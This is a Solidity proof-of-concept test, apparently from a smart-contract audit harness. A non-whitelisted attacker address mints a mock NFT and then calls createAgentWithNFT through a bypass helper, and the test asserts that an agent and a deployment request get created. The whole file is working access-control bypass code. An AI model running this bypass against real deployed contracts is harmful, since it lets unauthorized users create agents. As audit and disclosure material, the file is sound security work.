// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = bytes32(uint256(0x123456));
        string memory proposal = "base64proposal";
        string memory serverURL = "https://example.com";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "agent not created");
        assertTrue(blueprint.latestDeploymentRequestID(attacker) != bytes32(0), "no request for attacker");
    }
}
